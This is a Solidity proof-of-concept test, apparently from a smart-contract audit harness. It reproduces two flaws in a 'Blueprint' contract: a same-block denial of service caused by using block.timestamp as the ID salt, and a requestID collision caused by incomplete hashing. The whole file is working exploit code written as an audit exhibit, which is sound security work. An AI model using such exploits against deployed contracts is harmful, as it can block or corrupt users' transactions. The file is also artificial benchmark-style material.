// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_185_L06b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        // The exploit needs two transactions of the same sender to land in the same block
        _impact("cond_specific_timing", 1);

        address attacker = makeAddr("attacker");
        address victim = makeAddr("victim");

        // ------------------------------------------------------------------
        // Part 1: DoS - block.timestamp as the only salt in createProjectID
        // prevents a user from creating a second project in the same block.
        // ------------------------------------------------------------------
        vm.warp(1000);

        // Legitimate operation works the first time in this block
        vm.prank(victim);
        bool okBefore =
            _probe("createProjectID", address(blueprint), abi.encodeCall(BlueprintCore.createProjectID, ()));
        assertTrue(okBefore, "createProjectID failed before attack");

        // Attack activity in the very same block (attacker interacts with the protocol)
        vm.prank(attacker);
        blueprint.createProjectID();

        // The SAME legitimate operation by the SAME user now reverts:
        // projectId = keccak(block.timestamp, msg.sender, chainid) is identical,
        // so the second, distinct project creation is impossible ("projectId already exists").
        vm.prank(victim);
        bool okAfter =
            _probe("createProjectID", address(blueprint), abi.encodeCall(BlueprintCore.createProjectID, ()));
        assertFalse(okAfter, "victim could create a second project in the same block - no DoS");

        // ------------------------------------------------------------------
        // Part 2: requestID collision in proposalRequest - the hash omits
        // serverURL and projectId, so two DIFFERENT requests in the same block
        // alias to a single requestID and become indistinguishable / unfinalizable.
        // ------------------------------------------------------------------
        vm.warp(2000);

        string memory param = "eyJ0eXBlIjoiREEiLCJsYXRlbmN5Ijo1LCJtYXhfdGhyb3VnaHB1dCI6MjB9";
        bytes32 project1 = keccak256("attacker-project-one");
        bytes32 project2 = keccak256("attacker-project-two");

        // Two legitimate, distinct proposal requests (different project, different server URL),
        // submitted in the same block.
        vm.startPrank(attacker);
        bytes32 rid1 =
            blueprint.createProjectIDAndProposalRequest(project1, param, "https://server-one.crestal.network");
        bytes32 rid2 =
            blueprint.createProjectIDAndProposalRequest(project2, param, "https://server-two.crestal.network");
        vm.stopPrank();

        assertTrue(rid1 != bytes32(0), "first request failed");
        assertTrue(rid2 != bytes32(0), "second request failed");

        // Uniqueness invariant broken: two distinct requests share one requestID
        assertTrue(rid1 == rid2, "requestIDs are unique - no collision, claim not reproduced");
        _impact("broken_invariant", 1);
        _impact("request_id_collision", 1);

        // Onchain aliasing: both distinct projects point at the identical requestID,
        // so the backend can never distinguish or finalize the two requests separately.
        (, bytes32 req1,) = blueprint.getProjectInfo(project1);
        (, bytes32 req2,) = blueprint.getProjectInfo(project2);
        assertTrue(req1 == rid1, "project1 does not alias to collided requestID");
        assertTrue(req2 == rid1, "project2 does not alias to collided requestID");
        assertTrue(blueprint.getLatestProposalRequestID(attacker) == rid1, "latest requestID not aliased");
    }
}
